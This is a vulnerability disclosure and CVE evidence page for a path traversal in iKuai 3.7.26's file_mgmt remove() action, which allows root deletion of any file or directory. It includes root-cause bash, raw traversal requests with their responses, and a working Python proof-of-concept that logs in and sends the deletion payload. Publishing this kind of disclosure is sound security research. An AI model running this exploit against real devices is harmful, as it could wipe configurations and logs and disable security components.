# iKuai 3.7.26 — file_mgmt remove path traversal, root arbitrary file/directory deletion (CAN-2026-2045955)

**MITRE CAN:** CAN-2026-2045955
**Evidence date:** 2026-12-12 (mirror)  
**Status:** CVE ID requested via MITRE CNA-LR; this page is the durable evidence mirror.  
**Contact:** waterhunter2000@gmail.com

---

## Finding writeup

```
# iKuai 3.7.26 Build202609111743 — file_mgmt remove() 路径遍历 → root 任意文件/目录删除（CWE-22）

**状态：运行时三态实证完成（2026-11-29 夜）→ 厂商通知 → MITRE CNA-LR**
**CVSS 3.1**: AV:N/AC:L/PR:H/UI:N/S:U/C:N/I:H/A:H = 6.5（若考虑删配置库导致设备重置/安全功能失效的实际影响可评 7.2）
**前置条件**：USB 文件共享功能启用（/etc/disk_user 存在且至少有一个子目录）——即管理员正常使用该功能的状态；post-auth（admin）

## 根因

`/usr/ikuai/function/file_mgmt`（bash 脚本，由 `/etc/ikcommon` 单文件 loader 按 `FUNC_NAME`/`ACTION=$2` 分发）：

```bash
remove(){
	__entry_dir                          # cd /etc/disk_user$path（带前缀校验）
	if [ "$srcname" ]; then
		srcname=$(url_decode "$srcname")
	fi
	if ! rm -r "$srcname" 2>/dev/null ;then
		local file=$(ls -il | awk -vinode=$inode '$1==inode{print $NF}')
		...
}
```

**`srcname` 未经过任何名字校验**。同脚本内其它动作都有：
- `rename()` → `__check_valid_name1`（禁 `/`）
- `newdir()/newfile()` → `__check_valid_name2`（禁 `/\$\;\*\(\)\!\&`）
- `remove()` → **全无**

`cd /etc/disk_user$path` 只约束工作目录；`srcname` 用相对 `../` 即可逃逸到任意路径。框架全局参数黑名单
（拦 `$ ; | & ' " 空格 \n \r \` 反斜杠`）**不拦 `.` 和 `/`**，遍历串畅通；脚本还自带一次 `url_decode`（双重解码兜底）。

## 三态实证（容器内正版 3.7.26 引导镜像）

| 态 | 请求 | 结果 |
|---|---|---|
| S0 非遍历+不存在名 | remove{path:/sub, srcname:notexist.txt} | Success，无副作用 |
| S1 同目录正常删除 | newfile+remove | Success，文件真删（API 执行 rm 的对照） |
| **S2 遍历删任意文件** | remove{path:/sub, srcname:../../../tmp/canary_rm_test} | **/tmp/canary_rm_test 消失** |
| **S3 遍历递归删目录** | remove{path:/sub, srcname:../../../tmp/canary_dir} | **/tmp/canary_dir 整树消失（rm -r）** |

鉴权对照：未登录调任意 action → `10014 no login authentication`（post-auth 确认）。

## 影响

admin 一条 HTTP 请求即可让设备以 root 递归删除任意路径：
- 删 `/etc/mnt/ikuai/config.db`（配置库）→ 设备配置损毁/重置级 DoS
- 删日志库（`/etc/log/syslog.db` 等）→ 反取证
- 删安全组件文件（认证库/证书/规则库）→ 安全功能失效
- 与写原语（如已有升级包写入）组合可间接提升为 RCE 链

## 查重

- iKuai 全库 4 条 CVE：28075（下载）/40469（proxy SSRF）/34849（ActionLogin）不撞
- **CVE-2026-78799**（PRISMI-Team，公告 628B，无端点/无参数/无 PoC，范围 ≤3.7.23 Ent / ≤4.0.304-beta Free）=
  笼统的 "authorized path traversal RCE"。本 finding：①构建 **3.7.26 Build202609111743（晚于其上限）** 仍在
  ②具体 sink = file_mgmt `remove()` 的 srcname（未校验参数名/动作名都可指认）③原语 = root 删除（rm -r）而非其
  笼统 RCE 描述。MITRE 提交中已显式引用并作区分说明。

## 文件

| 文件 | 说明 |
|---|---|
| `poc_ikuai_file_mgmt_rm.py` | 纯标准库三态 PoC（--authorized 守卫），端到端 PASS |
| `evidence_20261129.txt` | S0-S3 原始请求/响应 + 根因 + 查重 |
| `file_mgmt_from_guest.sh` | 从运行机取回的脚本原文（静态证据） |
```

## Runtime PoC evidence

```
=== iKuai 3.7.26 Build202609111743 — file_mgmt remove() 任意文件删除 三态实证 (2026-11-29 夜) ===

[环境] ikuai_qemu 容器（qemu-system-x86_64 引导正版 3.7.26 镜像），guest 10.0.2.15:80，
容器内 socat/python3 发请求；前置条件模拟：USB 文件共享启用（/etc/disk_user/sub 存在）。

[S0] 非遍历 + 不存在名
POST /Action/call {"func_name":"file_mgmt","action":"remove","param":{"path":"/sub","srcname":"notexist.txt"}}
-> {"Result":30000,"ErrMsg":"Success"}   （无副作用）

[S1] 同目录正常删除（对照：API 真实执行 rm）
POST /Action/call {"func_name":"file_mgmt","action":"newfile","param":{"path":"/sub","newname":"normal.txt"}}
POST /Action/call {"func_name":"file_mgmt","action":"remove","param":{"path":"/sub","srcname":"normal.txt"}}
-> both {"Result":30000,...}；事后 ls /etc/disk_user/sub/ = 空（normal.txt 已删）✓

[S2] 遍历删除任意文件 ★
PRE : /tmp/canary_rm_test 存在（cat 可读, 42B）
POST /Action/call {"func_name":"file_mgmt","action":"remove","param":{"path":"/sub","srcname":"../../../tmp/canary_rm_test"}}
-> {"Result":30000,"ErrMsg":"Success"}
事后: cat /tmp/canary_rm_test -> "cat: can't open: No such file or directory"  ← root 删除 ✓

[S3] 遍历递归删除目录树 ★（rm -r）
PRE : /tmp/canary_dir/secret/data.txt ("TOPSECRET")
POST /Action/call {"func_name":"file_mgmt","action":"remove","param":{"path":"/sub","srcname":"../../../tmp/canary_dir"}}
-> {"Result":30000,"ErrMsg":"Success"}
事后: ls /tmp/canary_dir -> "No such file or directory"  ← 整棵目录树消失 ✓

[根因] /usr/ikuai/function/file_mgmt（bash，经 /etc/ikcommon 单文件 loader 分发）:
  remove(){ __entry_dir; srcname=$(url_decode "$srcname");
            if ! rm -r "$srcname";then ... }   ← srcname 无 __check_valid_name1/2 校验
  对比：rename() 用 name1(禁/)、newdir/newfile 用 name2(禁 /$;*()!&)，remove() 全无。
  cd /etc/disk_user$path 只约束"工作目录"，srcname 相对路径 ../ 可逃逸至任意位置。
  框架全局字符黑名单（$;|&'" 空格 等）不拦 "." 与 "/" → ../../ 通道畅通。

[鉴权] post-auth（未登录调用全部 action 返回 10014 no login authentication）

[查重] CVE-2026-78799（PRISMI-Team, ≤3.7.23 Ent/≤4.0.304-beta Free）= "authorized path
  traversal RCE"，628B 公告无端点/无参数/无 PoC。本 finding = 3.7.26（更新于其上限）
  的具体 sink（file_mgmt remove() srcname 删除原语，非其笼统 RCE 描述），已在 MITRE
  提交中显式引用并作区分说明。
```

## PoC script

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
iKuai (iKuai8) 3.7.26 Build202609111743 - Authenticated root arbitrary file/directory deletion
===============================================================================================
func_name=file_mgmt, action=remove: the "srcname" parameter is passed to
`rm -r "$srcname"` after `cd /etc/disk_user$path` WITHOUT any of the name
validations the sibling actions apply (rename uses __check_valid_name1,
newdir/newfile use __check_valid_name2).  A relative `../` path escapes the
disk-sharing root and deletes ANY file or directory as root (rm -r = recursive).

Precondition: the USB-disk file-sharing feature is in use (i.e. /etc/disk_user
exists with at least one subdirectory), which is the normal state whenever that
feature is configured.

Chain:
  1. POST /Action/login   {"username":"admin","passwd":<md5hex>,"remember":false}
  2. POST /Action/call    {"func_name":"file_mgmt","action":"remove",
                           "param":{"path":"/<existing-subdir>",
                                    "srcname":"../../../tmp/<target>"}}

Framework note: the global HTTP-parameter blacklist blocks `$ ; | & ' " space
\\n \\r backtick backslash` but NOT "." or "/", so `../` travels intact.

Three-state PoC (see evidence_20261129.txt):
  S0 non-traversal + nonexistent name  -> no effect
  S1 same-directory delete via newfile/remove -> file deleted (API really runs rm)
  S2 traversal delete of /tmp/canary_rm_test -> root deletes file
  S3 traversal delete of /tmp/canary_dir (tree) -> rm -r removes whole tree

Dedup: CVE-2026-78799 (PRISMI-Team) is a generic "authorized path traversal RCE"
against <= 3.7.23 Ent / <= 4.0.304-beta Free with no endpoint/parameter detail.
This finding targets 3.7.26 Build202609111743 (newer than their ceiling) with a
specific sink (file_mgmt remove -> rm -r) and a deletion primitive.

Stdlib only. Use only against devices you are authorized to test.
"""
import argparse
import hashlib
import http.cookiejar
import ipaddress
import json
import sys
import urllib.error
import urllib.parse
import urllib.request


def is_private(host: str) -> bool:
    try:
        ip = ipaddress.ip_address(host)
        return ip.is_private or ip.is_loopback or ip.is_link_local
    except ValueError:
        return host.endswith(".local")


def main():
    ap = argparse.ArgumentParser(description="iKuai 3.7.26 file_mgmt remove() root deletion")
    ap.add_argument("--target", required=True, help="http://host[:port]")
    ap.add_argument("--user", default="admin")
    ap.add_argument("--password", default="admin")
    ap.add_argument("--path", default="/sub", help="existing subdir under /etc/disk_user")
    ap.add_argument("--srcname", default="../../../tmp/canary_rm_test",
                    help="traversal target (relative to the disk-sharing subdir)")
    ap.add_argument("--canary", default=None,
                    help="run the S1/S2/S3 canary flow (must run on the target with root)")
    ap.add_argument("--authorized", action="store_true",
                    help="confirm you are authorized (required for non-private targets)")
    args = ap.parse_args()

    host = urllib.parse.urlparse(args.target).hostname or ""
    if not is_private(host) and not args.authorized:
        sys.exit("[!] target is not private/loopback; rerun with --authorized only if you "
                 "have explicit permission to test this host.")

    cj = http.cookiejar.CookieJar()
    op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))

    def post(path: str, obj) -> bytes:
        req = urllib.request.Request(args.target.rstrip("/") + path,
                                     data=json.dumps(obj).encode(),
                                     headers={"Content-Type": "application/json"})
        return op.open(req, timeout=15).read()

    login = post("/Action/login", {"username": args.user,
                                   "passwd": hashlib.md5(args.password.encode()).hexdigest(),
                                   "remember": False})
    print("[1] login ->", login[:80])

    call = {"func_name": "file_mgmt", "action": "remove",
            "param": {"path": args.path, "srcname": args.srcname}}
    print("[2] remove traversal ->", post("/Action/call", call)[:80])
    print("[*] verify: the target file/directory should no longer exist on the device.")


if __name__ == "__main__":
    main()
```
